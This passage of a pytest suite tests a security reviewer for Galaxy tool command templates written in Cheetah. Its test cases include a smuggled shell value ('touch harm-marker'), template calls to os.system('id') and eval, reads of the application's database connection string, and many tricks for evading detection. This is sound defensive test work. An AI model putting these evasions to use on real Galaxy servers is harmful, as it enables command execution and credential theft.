def test_unset_local_reads_a_job_parameter_only_where_one_reaches_the_template(
    tmp_path, template_job_parameters, keeps_undeclared, read
):
    path = os.path.join(tmp_path, "tool.xml")
    with open(path, "w") as fh:
        fh.write(
            f"""<tool id="t" name="t" version="1" profile="24.2"><command><![CDATA[{MAYBE_UNSET.replace("NAME", "zzz")}]]></command>
  <inputs>{INPUTS}</inputs><outputs><data name="out" format="txt"/></outputs></tool>"""
        )
    report = review_tool_source(
        get_tool_source(path),
        template_job_parameters=template_job_parameters,
        keeps_undeclared_job_parameters=keeps_undeclared,
    )
    assert any(ref.key == "zzz" for f in report.findings for ref in f.refs) is read


@pytest.mark.parametrize(
    "command",
    [
        # Every path and #def shares one #set global store.
        "#if $word == 'x'\n#set global $g = $free\n#else\n#set global $g = 'safe'\n#end if\ntool '$g'",
        # Where the #set global did not run, the name is the parameter.
        "#if $word == 'x'\n#set global $free = 'safe'\n#end if\ntool '$free'",
        "#for $r in $rows\n#set global $free = 'safe'\n#end for\ntool '$free'",
        "#if $word == 'x'\n#set global $free = 'safe'\n#end if\ntool '$getVar(\"free\")'",
        "#def show()\n$free#slurp\n#end def\ntool '$show()'\n#set global $free = 'safe'",
    ],
)
def test_set_global_that_may_not_have_run_leaves_the_parameter_of_its_name(tmp_path, command):
    compile_template(command)
    assert ("shell-injection", "high") in rules(review(tmp_path, command))


@pytest.mark.parametrize(
    "command",
    [
        "#set global $free = 'safe'\ntool '$free'",
        "#set global $free = 'safe'\n#def show()\n$free#slurp\n#end def\ntool '$show()'",
        "#if $word == 'x'\n#set global $free = 'safe'\n#else\n#set global $free = 'ok'\n#end if\ntool '$free'",
    ],
)
def test_set_global_that_ran_on_every_path_is_its_value(tmp_path, command):
    compile_template(command)
    assert rules(review(tmp_path, command)) == set()


@pytest.mark.parametrize(
    "template_job_parameters,keeps_undeclared,read",
    [(frozenset({"dbkey"}), False, False), (frozenset({"foo"}), False, True), (frozenset(), True, True)],
)
def test_get_var_of_a_name_no_input_has_reads_the_job_parameter_that_reaches_the_template(
    tmp_path, template_job_parameters, keeps_undeclared, read
):
    path = os.path.join(tmp_path, "tool.xml")
    with open(path, "w") as fh:
        fh.write("""<tool id="t" name="t" version="1" profile="24.2"><options sanitize="false"/>
  <command><![CDATA[tool '$getVar("foo", "")']]></command>
  <inputs><param name="word" type="text"/></inputs><outputs><data name="out" format="txt"/></outputs></tool>""")
    report = review_tool_source(
        get_tool_source(path),
        template_job_parameters=template_job_parameters,
        keeps_undeclared_job_parameters=keeps_undeclared,
    )
    assert (("shell-injection", "high") in rules(report)) is read


@pytest.mark.parametrize(
    "tool_type,check_values", [("data_source", ""), ("data_source_async", ""), ("", ' check_values="false"')]
)
def test_data_source_tools_keep_their_job_parameters(tmp_path, tool_type, check_values):
    path = os.path.join(tmp_path, "tool.xml")
    attrs = f' tool_type="{tool_type}"' if tool_type else ""
    with open(path, "w") as fh:
        fh.write(
            f"""<tool id="t" name="t" version="1" profile="24.2"{attrs}><options sanitize="false"/>
  <command><![CDATA[tool '$__galaxy_url__']]></command>
  <inputs{check_values}><param name="word" type="text"/></inputs><outputs><data name="out" format="txt"/></outputs></tool>"""
        )
    assert ("shell-injection", "high") in rules(review_tool_source(get_tool_source(path)))


@pytest.mark.parametrize(
    "command,expected",
    [
        # The default sanitizer runs, not the param's letters-only one.
        ("tool '${letters.strip()}'", {("option-injection", "low")}),
        # A plain string has no `.value`: the template fails there.
        ("tool '$letters.value'", set()),
        # A baseurl param is the request's value, not the tool's.
        ("tool $url", {("argument-injection", "medium"), ("option-injection", "low")}),
        # So is a param whose wrapper writes the value as it is.
        ("tool '$col' '$uri'", {("option-injection", "low")}),
    ],
)
def test_inputs_without_parameter_wrappers_are_default_sanitized_strings(tmp_path, command, expected):
    path = os.path.join(tmp_path, "tool.xml")
    with open(path, "w") as fh:
        fh.write(f"""<tool id="t" name="t" version="1" profile="24.2">
  <command><![CDATA[{command}]]></command>
  <inputs check_values="false"><param name="letters" type="text">
    <sanitizer><valid initial="string.ascii_letters"/></sanitizer></param>
    <param name="url" type="baseurl" value="/tool_runner"/>
    <param name="col" type="color" value="#000000"/><param name="uri" type="directory_uri"/></inputs>
  <outputs><data name="out" format="txt"/></outputs></tool>""")
    assert rules(review_tool_source(get_tool_source(path))) == expected


@pytest.mark.parametrize(
    "name", ["__galaxy_url__", "__history_id__", "__datatypes_config__", "GALAXY_DATATYPES_CONF_FILE", "__job_resource"]
)
@pytest.mark.parametrize(
    "check_values,keeps,read", [("", None, False), (' check_values="false"', None, True), ("", True, True)]
)
def test_galaxy_names_a_job_parameter_replaces_in_a_tool_that_keeps_them_all(tmp_path, name, check_values, keeps, read):
    path = os.path.join(tmp_path, "tool.xml")
    with open(path, "w") as fh:
        fh.write(
            f"""<tool id="t" name="t" version="1" profile="24.2"><options sanitize="false"/>
  <command><![CDATA[tool '${name}' && cat ${{open($__tool_directory__ + '/x').read()}} ${{open(${name} + '/x').read()}}]]></command>
  <inputs{check_values}><param name="word" type="text"/></inputs><outputs><data name="out" format="txt"/></outputs></tool>"""
        )
    report = review_tool_source(get_tool_source(path), keeps_undeclared_job_parameters=keeps)
    assert (("shell-injection", "high") in rules(report)) is read
    # A file under a directory of Galaxy is not a read of the job's data; one the job names is.
    assert any("content of a file" in (f.source or "") for f in report.findings) is read


@pytest.mark.parametrize(
    "command,expected",
    [
        ("#block b\ntool '$free'\n#end block b", True),
        ("#block b\n#set $free = 'safe'\ntool '${''.join($free for _x in [1])}'\n#end block b", True),
        ("#block outer\n#block inner\ntool '$free'\n#end block inner\n#end block outer", True),
        ("#block b\ntool '$word'\n#end block b", False),
    ],
)
def test_text_of_a_block_is_read_where_the_block_is(tmp_path, command, expected):
    compile_template(command)
    assert (("shell-injection", "high") in rules(review(tmp_path, command))) is expected


RE = "#import re\n"


@pytest.mark.parametrize(
    "command,expected",
    [
        ("tool '${''.join(map(lambda _x: $free, [1]))}'", True),
        ("#set $f = lambda _x: str($free)\ntool '${''.join(map(f, [1]))}'", True),
        ("tool '${''.join(map(lambda x: x, [$free]))}'", True),
        ("tool '${''.join(map(str, [$word]))}'", False),
        # int(), float() and bool() give numbers.
        ("tool '${' '.join(map(str, map(int, str($free).split(','))))}'", False),
        ("tool '${' '.join(map(str, map(float, [$free])))}'", False),
        ("tool '${' '.join(map(str, map(bool, [$free])))}'", False),
        # A local of their name is not the builtin.
        ("#set $int = lambda x: x\ntool '${' '.join(map(str, map(int, str($free).split(','))))}'", True),
        ("#set $bool = str\ntool '${' '.join(map(str, map(bool, [$free])))}'", True),
        ("#set $str = lambda x: $free\ntool '${''.join(map(str, [$word]))}'", True),
        # A pure lambda that makes a literal substitution in its argument gives the argument with it made.
        (RE + "tool '${''.join(map(lambda x: re.sub('[^\\w]', '_', x), [$free]))}'", False),
        (RE + "tool '${''.join(map(lambda x: re.sub('[^\\w]', '_', str(x)), [$free]))}'", False),
        (RE + "#set $f = lambda x: re.sub('[^\\w]', '_', x)\ntool '${f($free)}'", False),
        (RE + "tool '${(lambda x: re.sub('[^\\w]', '_', x))($free)}'", False),
        # filter() gives the elements as they are.
        (RE + "tool '${''.join(filter(lambda x: re.sub('[^\\w]', '_', x), [$free]))}'", True),
        # Not a literal pattern or replacement, a count, flags, a back reference.
        (RE + "tool '${''.join(map(lambda x: re.sub(str($text), '_', x), [$free]))}'", True),
        (RE + "tool '${''.join(map(lambda x: re.sub('[^\\w]', str($text), x), [$free]))}'", True),
        (RE + "tool '${''.join(map(lambda x: re.sub('[^\\w]', '_', x, 1), [$free]))}'", True),
        (RE + "tool '${''.join(map(lambda x: re.sub('[^\\w]', '_', x, flags=re.I), [$free]))}'", True),
        (RE + "tool '${''.join(map(lambda x: re.sub('([^\\w])', '\\\\1', x), [$free]))}'", True),
        # Another body, another argument, or another call.
        (RE + "tool '${''.join(map(lambda x: re.sub('[^\\w]', '_', x) + x, [$free]))}'", True),
        (RE + "tool '${''.join(map(lambda x, y='a': re.sub('[^\\w]', '_', x), [$free]))}'", True),
        (RE + "tool '${''.join(map(lambda x: re.subn('[^\\w]', '_', x)[0], [$free]))}'", True),
        (RE + "tool '${(lambda x: re.sub('[^\\w]', '_', x))(x=$free)}'", True),
        (RE + "tool '${''.join(map(lambda x: re.sub('[^\\w]', '_', x), [$free], [$free]))}'", True),
        # The pattern and the replacement are judged as they are outside a lambda.
        (RE + "tool '${''.join(map(lambda x: re.sub(';', '', x), [$free]))}'", True),
        (RE + "tool ${''.join(map(lambda x: re.sub('[^\\w]', ';', x), [$free]))}", True),
        # A callable joined with another, or passed to a builtin that gives the elements.
        (
            RE + "#set $f = lambda x: re.sub('[^\\w]', '_', x)\n#if $text == 'a'\n#set $f = lambda x: x\n#end if\n"
            "tool '${f($free)}'",
            True,
        ),
        (RE + "#set $f = lambda x: re.sub('[^\\w]', '_', x)\ntool '${''.join(sorted([$free], key=f))}'", True),
        # `re` that is not the module.
        ("#from os import path as re\ntool '${''.join(map(lambda x: re.sub('[^\\w]', '_', x), [$free]))}'", True),
        (
            RE
            + "#set $fs = [lambda x: re.sub('[^\\w]', '_', x) for re in [re, $free]]\ntool '${''.join(map($fs[1], [$free]))}'",
            True,
        ),
        # A lambda the review does not follow: `re` is a local the template sets again.
        (RE + "#set $f = lambda x: re.sub('[^\\w]', '_', x)\n#set re = $free\ntool '${f($free)}'", True),
    ],
)
def test_map_gives_what_its_function_returns(tmp_path, command, expected):
    compile_template(command)
    assert (("shell-injection", "high") in rules(review(tmp_path, command))) is expected


RAW = "a';touch harm-marker;'"


def rendered_raw(command: str) -> bool:
    """Whether Cheetah renders the raw value of `$free` into the command."""
    namespace = {"free": RAW, "word": "word", "text": "text"}
    return RAW in str(Template(command, searchList=[namespace]))


LAMBDA_NOT_FOLLOWED = "command: what a lambda does was not analysed"


@pytest.mark.parametrize(
    "command",
    [
        # The body reads a local the template sets again before the call.
        "#set $s = 'safe'\n#set $f = lambda: s\n#set $s = str($free)\ntool '${f()}'",
        "#set $s = 'safe'\n#set $f = lambda: (lambda: s)()\n#set $s = str($free)\ntool '${f()}'",
        "#set $s = 'safe'\n#set $f = lambda: [s for _x in [1]][0]\n#set $s = str($free)\ntool '${f()}'",
        "#set $s = 'safe'\n#set $f = lambda: (lambda x=s: x)()\n#set $s = str($free)\ntool '${f()}'",
        "#set global $g = 'safe'\n#set $f = lambda: $g\n#set global $g = str($free)\ntool '${f()}'",
        "#set global $g = 'safe'\n#set $f = lambda: $getVar('g')\n#set global $g = str($free)\ntool '${f()}'",
        (
            "#def h\n#return $g\n#end def\n#set global $g = 'safe'\n#set $f = lambda: $h\n"
            "#set global $g = str($free)\ntool '${f()}'"
        ),
        # It changes a list of the template's with what the call passes.
        "#set $acc = []\n#set $f = lambda x: acc.append(x)\n#silent $f(str($free))\ntool '${''.join($acc)}'",
        "#set $acc = []\n#silent list(map(lambda x: acc.append(x), [str($free)]))\ntool '${''.join($acc)}'",
        # A local passed in under another name.
        "#set $acc = []\n#set $f = lambda a: a.append(str($free))\n#silent $f($acc)\ntool '${''.join($acc)}'",
        "#set $acc = []\n#set $f = lambda a: a.__iadd__([str($free)])\n#silent $f($acc)\ntool '${''.join($acc)}'",
        "#set $acc = []\n#set $f = lambda x, a=acc: a.extend([x])\n#silent $f(str($free))\ntool '${''.join($acc)}'",
        (
            "#set $acc = []\n#set $f = lambda a: [b.append(str($free)) for b in [a]]\n#silent $f($acc)\n"
            "tool '${''.join($acc)}'"
        ),
        "#set global $acc = []\n#set $f = lambda: $acc.append(str($free))\n#silent $f()\ntool '${''.join($acc)}'",
        (
            "#set $s = set()\n#set $f = lambda a, v: a.symmetric_difference_update({v})\n#silent $f($s, str($free))\n"
            "tool '${''.join($s)}'"
        ),
        "#set $d = {'k': 'safe'}\n#set $f = lambda: [1 for d['k'] in [str($free)]]\n#silent $f()\ntool '${d['k']}'",
        # `$g` of a nested lambda is a lookup: only its own frame holds the outer argument `g`.
        "#set global $g = 'safe'\n#set $f = lambda g: (lambda: $g)()\n#set global $g = str($free)\ntool '${f('safe')}'",
        "#def h\n#return str($free)\n#end def\n#set $f = lambda h: (lambda: $h)()\ntool '${f('safe')}'",
        # Attributes of the frame's locals dict come before the namespace.
        "#set global $g = 'safe'\n#set $f = lambda: $get('SL')[0]['g']\n#set global $g = str($free)\ntool '${f()}'",
        # Reordering a list moves a value to a position the analysis read as another.
        "#set $acc = ['safe', str($free)]\n#set $f = lambda a: a.reverse()\n#silent $f($acc)\ntool '${acc[0]}'",
    ],
)
def test_lambda_the_review_does_not_follow_is_code(tmp_path, command):
    assert rendered_raw(command)
    report = review(tmp_path, command)
    assert ("template-lambda", "high") in rules(report, "capability")
    assert LAMBDA_NOT_FOLLOWED in report.unanalyzed
    assert report.unchecked_locations == {"command": "parts of it were not analysed"}


@pytest.mark.parametrize(
    "command",
    [
        "#set $f = lambda: (y := 1)\ntool '${f()}'",
        "#set $f = lambda x: $x.__class__\ntool '${f(1)}'",
        "#set $f = lambda x: x._private\ntool '${f(1)}'",
        "#set $f = lambda x: vars()\ntool '${f(1)}'",
        "#set $f = lambda x: getattr(x, 'real')\ntool '${f(1)}'",
        "#set $f = lambda x: $getattr(x, 'real')\ntool '${f(1)}'",
        "#set $f = lambda x: type(x)\ntool '${f(1)}'",
        "#set $f = lambda x: $self\ntool '${f(1)}'",
        "#set $f = lambda x: (yield x)\ntool '${f(1)}'",
        # A local, an import or any import of a module can rebind a builtin.
        "#set $str = 'x'\n#set $f = lambda x: str(x)\ntool '${f(1)}'",
        "#from os.path import *\n#set $f = lambda x: str(x)\ntool '${f(1)}'",
        "#from json import dumps as str\n#set $f = lambda x: str(x)\ntool '${f(1)}'",
        "#def h($n)\n#set $f = lambda x: x + n\n${f(1)}#slurp\n#end def\ntool '$h(1)'",
        "#attr $f = lambda x: x.append(1)\ntool",
    ],
)
def test_lambda_that_reaches_more_than_its_arguments_is_code(tmp_path, command):
    compile_template(command)
    report = review(tmp_path, command)
    assert ("template-lambda", "high") in rules(report, "capability")
    assert LAMBDA_NOT_FOLLOWED in report.unanalyzed


@pytest.mark.parametrize(
    "command,expected",
    [
        # alerax
        (
            (
                "#set $trees = sorted($flat, key=lambda x: str(x.element_identifier))\n#for $t in $trees\n"
                "tool '$t.element_identifier'\n#end for"
            ),
            {("shell-injection", "high"), ("option-injection", "low")},
        ),
        # vcflib vcfselectsamples, samtools slice_bam
        (
            "tool ${ ' '.join( map( lambda x:'\"%s\"' % ( x ), str($text ).split(\",\") ) ) }",
            {("argument-injection", "medium"), ("option-injection", "low")},
        ),
        # bowtie2 and the read group macros
        (
            (
                "#import itertools\n#set $common_prefix = ''.join([c[0] for c in itertools.takewhile(lambda x: all(x[0]"
                " == y for y in x), zip(*[$word, $text]))])\ntool '$common_prefix'"
            ),
            {("option-injection", "low")},
        ),
        # make_EAR
        (
            (
                "#import json\n#set $yq = lambda value: json.dumps(value, ensure_ascii=False)\n"
                "tool: $yq(str($text).strip())"
            ),
            {("argument-injection", "medium"), ("option-injection", "low")},
        ),
        (
            "#set $label = 'sample'\n#set $quoted = lambda: \"'%s'\" % $label.value\ntool ${quoted()}",
            {("shell-injection", "high"), ("option-injection", "low")},
        ),
        ("#set $f = lambda v: $v\ntool '${f('safe')}'", set()),
        ("#set $s = 'safe'\n#set $f = lambda x=$s: $x\ntool '${f()}'", set()),
        ("#set $acc = []\n#set $f = lambda x=acc: len(x)\ntool '${f()}'", set()),
        ("#set $f = lambda x: (lambda y: x + y)(1)\ntool '${f(1)}'", set()),
        ("#set $f = lambda x: [y.strip() for y in x.split(',') if y]\ntool '${f($word)}'", set()),
        ("#set $f = lambda x: $input\ntool '${f(1)}'", set()),
        ("#set global $g = lambda x: str(x)\ntool '${g($word)}'", set()),
    ],
)
def test_pure_lambda_is_read_as_a_function_of_its_arguments(tmp_path, command, expected):
    compile_template(command)
    report = review(tmp_path, command)
    assert not any(f.rule == "template-lambda" for f in report.findings)
    assert report.unanalyzed == []
    assert rules(report) == expected


def test_lambda_reading_the_application_object_is_flagged_for_that_alone(tmp_path):
    # crossmap
    command = (
        'tool "${filter(lambda x: str( x[1] ) == str($word), '
        "$__app__.tool_data_tables['liftOver'].get_fields())[0][2] }\""
    )
    report = review(tmp_path, command)
    assert rules(report, "capability") == {("template-app-access", "high")}
    assert report.unanalyzed == []


@pytest.mark.parametrize(
    "command",
    [
        "#import json\n#set $yq = lambda value: json.dumps(value, ensure_ascii=False)\ntool '${yq($free)}'",
        "#set $q = lambda value: \"'%s'\" % value\ntool ${q($free)}",
        "tool ${ ' '.join( map( lambda x:'\"%s\"' % ( x ), str($free ).split(\",\") ) ) }",
        "#set $l = sorted([$free], key=lambda x: str(x))\ntool '${l[0]}'",
        "#import itertools\n#set $l = ''.join(itertools.takewhile(lambda x: True, str($free)))\ntool '$l'",
        "#set $l = list(filter(lambda x: str(x), [$free]))\ntool '${l[0]}'",
        "#set $f = lambda p: ' '.join(map(lambda x: x, str(p).split(',')))\ntool '${f($free)}'",
        "#set $fs = [lambda x: x]\ntool '${fs[0]($free)}'",
        # A pure lambda passed on carries what it gives.
        "#set $h = lambda: $free\n#set $g = lambda f: f()\ntool '${g(h)}'",
        "#set $f = lambda: lambda: $free\ntool '${f()()}'",
        "#set $d = {'a': lambda: $free}\ntool '${d['a']()}'",
        "#import collections\ntool '${collections.defaultdict(lambda: $free)['k']}'",
        "tool '${next(iter(lambda: $free, None))}'",
        "#import re\ntool '${re.sub('x', lambda m: $free, 'x')}'",
        "#import json\ntool '${json.dumps({1}, default=lambda o: $free)}'",
        "tool '${ {}.get('k', lambda: $free)() }'",
        "#import re\ntool '${re.sub('x', str($free).format, 'x')}'",
    ],
)
def test_values_pass_through_a_pure_lambda(tmp_path, command):
    assert rendered_raw(command)
    report = review(tmp_path, command)
    assert ("shell-injection", "high") in rules(report)
    assert report.unanalyzed == []


@pytest.mark.parametrize(
    "command,note",
    [
        # A method that changes a list, passed on as a value.
        ("#set $acc = []\n#silent list(filter(acc.append, [str($free)]))", "`.append` is passed on as a value"),
        ("#set $acc = []\n#silent sorted([str($free)], key=acc.append)", "`.append` is passed on as a value"),
        (
            "#import itertools\n#set $acc = []\n#silent list(itertools.starmap(acc.append, [(str($free),)]))",
            "`.append` is passed on as a value",
        ),
        (
            "#set $acc = []\n#set $f = lambda x, m=acc.append: m(x)\n#silent $f(str($free))",
            "`.append` is passed on as a value",
        ),
        (
            "#set $acc = []\n#set $f = lambda x, m: list(map(m, [x]))\n#silent $f(str($free), acc.append)",
            "`.append` is passed on as a value",
        ),
        ("#set $acc = [[]]\n#silent list(map(acc[0].append, [str($free)]))", "`.append` is passed on as a value"),
        # Called on a type, with the list as its argument.
        (
            "#set $acc = []\n#silent list.append($acc, str($free))",
            "`.append` is called on `list`, which is not a local of the template",
        ),
        (
            "#set $acc = []\n#silent list(map(list.append, [$acc], [str($free)]))",
            "`.append` is called on `list`, which is not a local of the template",
        ),
        # Called on a name a comprehension binds: the local under another name.
        (
            "#set $acc = []\n#silent [a.append(str($free)) for a in [acc]]",
            "`.append` is called on `a`, which is not a local of the template",
        ),
        (
            "#set $acc = []\n#silent [$a.append(str($free)) for $a in [$acc]]",
            "`.append` is called on `$a`, which is not a local of the template",
        ),
        ("#set $d = {'k': 'safe'}\n#silent [None for d['k'] in [str($free)]]", "a comprehension stores into `d['k']`"),
        # Called on a value that is the list itself.
        (
            "#set $acc = []\n#silent type(acc).append(acc, str($free))",
            "`.append` is called on `type(acc)`, which is not a local of the template",
        ),
        (
            "#set $acc = []\n#silent (acc if True else []).append(str($free))",
            "`.append` is called on `acc if True else []`, which is not a local of the template",
        ),
        (
            "#import operator\n#set $acc = []\n#silent operator.iadd(acc, [str($free)])",
            "`operator.iadd` changes its argument in place",
        ),
    ],
)
def test_changes_in_place_the_review_does_not_follow(tmp_path, command, note):
    command += "\ntool '${acc[0]}'" if "acc" in command else "\ntool '${d['k']}'"
    assert rendered_raw(command)
    report = review(tmp_path, command)
    assert f"command: {note}, what it changes was not followed" in report.unanalyzed
    assert report.unchecked_locations == {"command": "parts of it were not analysed"}


@pytest.mark.parametrize(
    "command",
    [
        "#set $acc = []\n#silent $acc.append(str($free))\ntool '${acc[0]}'",
        "#set $acc = []\n#silent acc.append(str($free))\ntool '${acc[0]}'",
        "#set $acc = []\n#silent list(map(acc.append, [str($free)]))\ntool '${acc[0]}'",
        "#set $acc = []\n#silent [acc.append(str(x)) for x in [$free]]\ntool '${acc[0]}'",
        "#set $d = {}\n#set $d['k'] = []\n#silent $d['k'].append('x')\ntool '${d['k'][0]}'",
        "#def h($acc)\n#silent $acc.append('x')\n#end def\ntool",
        "#set $acc = []\n#silent $map(acc.append, [str($free)])\ntool '${acc[0]}'",
        "#set $d = {}\n#silent $d.setdefault('k', []).append('x')\ntool",
    ],
)
def test_changes_in_place_the_review_follows(tmp_path, command):
    assert not review(tmp_path, command).unanalyzed


GROUP = """
<conditional name="c">
  <param name="sel" type="select"><option value="a">a</option></param>
  <when value="a"><param name="t" type="text"><sanitizer sanitize="false"/></param></when>
</conditional>
"""


@pytest.mark.parametrize(
    "command",
    [
        "#for $v in $c.values()\ntool '$v'\n#end for",
        "#for $k, $v in $c.items()\ntool '$v'\n#end for",
        "tool '${c.get('t')}'",
        "#set $k = 't'\ntool '${c.get($k)}'",
        "tool '${c.get('none', $c.t)}'",
        "tool '${ {}.get('x', $c.t) }'",
    ],
)
def test_parameters_read_through_the_dict_of_a_group(tmp_path, command):
    assert ("shell-injection", "high") in rules(review(tmp_path, command, inputs=GROUP))


@pytest.mark.parametrize(
    "command",
    [
        "#silent $c.update({'sel': $free})\ntool '$c.sel'",
        "#silent $c.__setitem__('sel', $free)\ntool '$c.sel'",
        "#silent $c.setdefault('x', $free)\ntool '$c.x'",
        "#set $d = $c.copy()\ntool '$d.t'",
        "tool '${c.pop('t')}'",
    ],
)
def test_a_group_changed_or_copied_is_not_followed(tmp_path, command):
    report = review(tmp_path, command, inputs=INPUTS + GROUP)
    assert any("of a conditional or section, its values were not followed" in note for note in report.unanalyzed)


def test_a_group_looked_up_by_a_literal_key_is_that_parameter(tmp_path):
    assert rules(review(tmp_path, "tool '${c.get('sel')}'", inputs=GROUP)) == set()


def test_script_read_from_standard_input_is_a_program(tmp_path):
    report = review(tmp_path, "R --vanilla < '$script'", CONFIG.format("<![CDATA[x = $text]]>"))
    assert ("configfile-injection", "high") in rules(report)


@pytest.mark.parametrize(
    "command,expected",
    [
        ("#from os import system\n#silent $system('id')\ntool", ("template-exec", "critical")),
        ("#import os as o\n#silent o.system('id')\ntool", ("template-exec", "critical")),
        ("#set $o = $os\n#silent $o.system('id')\ntool", ("template-reflection", "high")),
        # The assignment never runs, so `$eval` is still the builtin.
        ("#if False\n#set $eval = 1\n#end if\ntool ${eval('1')}", ("template-exec", "critical")),
        ("tool ${getVar('__app__').config.database_connection}", ("template-app-access", "high")),
        ("tool ${getVar('__ap' + 'p__')}", ("template-reflection", "medium")),
        # getVar drops `$` from the name.
        ("tool ${getVar('$__app__').config.database_connection}", ("template-app-access", "high")),
        ("tool ${getVar('input.unsanitized.history.name')}", ("template-model-access", "medium")),
        ("tool ${self.getVar('__app__').config.database_connection}", ("template-app-access", "high")),
        # The template object comes before the namespace.
        ("tool ${getVar('searchList')()}", ("template-reflection", "high")),
        ("#set $searchList = 1\ntool ${getVar('searchList')()}", ("template-reflection", "high")),
        ("tool ${getVar('_CHEETAH__searchList')}", ("template-reflection", "medium")),
        ("#def evil()\n#return 1\n#end def\ntool ${getVar('evil')}", ("template-reflection", "medium")),
        # The #set global may run after the read, or never.
        (
            "tool ${getVar('__app__.config.database_connection')}\n#if False\n#set global $__app__ = 1\n#end if",
            ("template-app-access", "high"),
        ),
        ("tool $os.system('id')", ("template-exec", "critical")),
        ("#def f($x=__import__('os').system('id'))\n#end def\ntool", ("template-exec", "critical")),
        ("#import operator\ntool ${operator.methodcaller('system', 'id')}", ("template-reflection", "high")),
    ],
)
def test_capability_evasions_found_by_review(tmp_path, command, expected):
    assert expected in rules(review(tmp_path, command), kind="capability")


@pytest.mark.parametrize(
    "command",
    [
        "#for $i, $os in enumerate($flat)\ntool '${os}'\n#end for",
        "#set commands = []\n#silent commands.append('a')\n#for $c in $commands\ntool $c\n#end for",
        "#set commands = []\n#if $choice == 'a'\n#silent commands.append('a')\n#end if\n#for c in commands\ntool $c\n#end for",
        "#set $eval = 'a' + str($count)\n#if $eval != 'a'\ntool\n#end if",
        "#if $choice == 'a'\n#set $os = str($text).upper()\ntool '$os'\n#end if",
        "#set $os = [$text, $count]\n#set $sys = $os\ntool '${sys[0]}'",
        # Python reads a name the method assigns as its local, even before the assignment: there it raises.
        "#if False\n#set eval = 1\n#end if\n#silent eval('1')\ntool",
        # A comprehension reads a name of the method around it in that method's locals.
        "#set $os = $text\n#silent [os.system('id') for x in [1]]\ntool",
        # So do a function and a class nested in it.
        "#set $os = $text\n<% def f():\n    return os.system('id') %>\ntool",
        "#set $os = $text\n<% class C:\n    x = os.system %>\ntool",
        # A list changed in place is still a list.
        "#set commands = []\n#silent commands.append($text)\ntool ${commands.getoutput('id')}",
    ],
)
def test_locals_named_like_modules_are_the_locals(tmp_path, command):
    assert rules(review(tmp_path, command), kind="capability") == set()


@pytest.mark.parametrize(
    "command,expected",
    [
        ("#if $choice == 'a'\n#set $os = 1\n#end if\ntool ${os.system('id')}", ("template-exec", "critical")),
        ("#for $os in $flat\n#pass\n#end for\ntool ${os.system('id')}", ("template-exec", "critical")),
        ("#try\n#set $os = 1\n#except\n#pass\n#end try\ntool ${os.system('id')}", ("template-exec", "critical")),
        ("tool ${os.system('id')}\n#set $os = 1", ("template-exec", "critical")),
        ("#set $os = 1\n#del os\ntool ${os.system('id')}", ("template-exec", "critical")),
        ("<% import os %>\n#set $os = 1\ntool ${os.system('id')}", ("template-exec", "critical")),
        ("#set $os = 1\n<% global os %>\ntool ${os.system('id')}", ("template-exec", "critical")),
        ("#def f($os)\n${os.system('id')}\n#end def\ntool $f(1)", ("template-exec", "critical")),
        ("#set $eval = 'x'\n#def f()\n${eval('1')}\n#end def\ntool $f()", ("template-exec", "critical")),
        ("#set $os = 1\n#silent (lambda: $os.system('id'))()\ntool", ("template-exec", "critical")),
        ("#set $os = 1\ntool ${[$os.system('id') for x in [1]]}", ("template-exec", "critical")),
        ("#set $os = []\n#silent [os.system('id') for os in $flat]\ntool", ("template-exec", "critical")),
        # What the local is set to must be built from literals and inputs, and the builtins that compute.
        ("#set $eval = $eval\ntool ${eval('1')}", ("template-exec", "critical")),
        ("#set $m = $os\n#set $os = $m\ntool ${os.system('id')}", ("template-exec", "critical")),
        ("#set $os = 1\n#set $os = $sys\ntool ${os.system('id')}", ("template-exec", "critical")),
        ("#set global $g = $sys\n#set $os = $g\ntool ${os.system('id')}", ("template-exec", "critical")),
        ("#set $os = [$sys][0]\ntool ${os.system('id')}", ("template-exec", "critical")),
        ("#set $os = $text.__class__\ntool ${os.system('id')}", ("template-exec", "critical")),
        ("#set $os = $getVar('sys')\ntool ${os.system('id')}", ("template-exec", "critical")),
        ("#from os import system as str\n#set $os = str('x')\ntool ${os.system('id')}", ("template-exec", "critical")),
        # A generator expression runs in a frame of its own, on every Python.
        ("#set $os = 1\ntool ${list($os.system('id') for x in [1])}", ("template-exec", "critical")),
        # What a local holds after a change in place is not what it was set to.
        ("#set l = [1]\n#set l[0] = $sys\n#set os = l[0]\ntool ${os.system('id')}", ("template-exec", "critical")),
        ("#set l = []\n#silent l.append($sys)\n#set os = l[0]\ntool ${os.system('id')}", ("template-exec", "critical")),
        (
            "#set d = {}\n#silent $d.update({'k': $sys})\n#set os = d['k']\ntool ${os.system('id')}",
            ("template-exec", "critical"),
        ),
        (
            "#def f($x)\n#end def\n#set l = [1]\n$f(l)\n#set os = l[0]\ntool ${os.system('id')}",
            ("template-exec", "critical"),
        ),
    ],
)
def test_names_of_modules_that_are_not_always_the_local(tmp_path, command, expected):
    assert expected in rules(review(tmp_path, command), kind="capability")


NESTED = """<conditional name="c">
  <param name="s" type="select"><option value="a">a</option></param><when value="a">{}</when>
</conditional>"""


@pytest.mark.parametrize(
    "command,extra,expected",
    [
        # A name Cheetah's module globals or Python's builtins answer is an input only at the top level.
        (
            "tool ${types.FunctionType}",
            NESTED.format('<param name="types" type="text"/>'),
            ("template-exec", "critical"),
        ),
        (
            "#set $x = $types\ntool ${x.CodeType}",
            NESTED.format('<param name="types" type="text"/>'),
            ("template-reflection", "high"),
        ),
        (
            "tool ${logging.os.system('id')}",
            NESTED.format('<param name="logging" type="text"/>'),
            ("template-exec", "critical"),
        ),
        ("tool ${dir()}", NESTED.format('<param name="dir" type="text"/>'), ("template-reflection", "high")),
        # Galaxy adds a nested dataset input to the top level only for job records of old releases.
        (
            "tool ${os.system('id')}",
            NESTED.format('<param name="os" type="data" format="txt"/>'),
            ("template-exec", "critical"),
        ),
        (
            "tool ${eval('1')}",
            NESTED.format('<param name="eval" type="data" format="txt"/>'),
            ("template-exec", "critical"),
        ),
        # Cheetah's own frame locals answer before any input of their name.
        ("tool ${self.getFileContents('/tmp/x')}", '<param name="self" type="text"/>', ("template-file-io", "high")),
        ("tool ${SL.pop(1)}", '<param name="SL" type="text"/>', ("template-reflection", "high")),
        ("tool ${SL.pop(1)}", "", ("template-reflection", "high")),
        # The template classes, and `super()` in Python code, which gives the template object.
        ("tool ${DynamicallyCompiledCheetahTemplate.compile(source='x')}", "", ("template-exec", "critical")),
        ("#set $k = $Template\ntool ${k}", "", ("template-reflection", "high")),
        ("tool ${Template.compile(source='x')}", "", ("template-exec", "critical")),
        ("#set x = super().getFileContents('/tmp/x')\ntool $x", "", ("template-file-io", "high")),
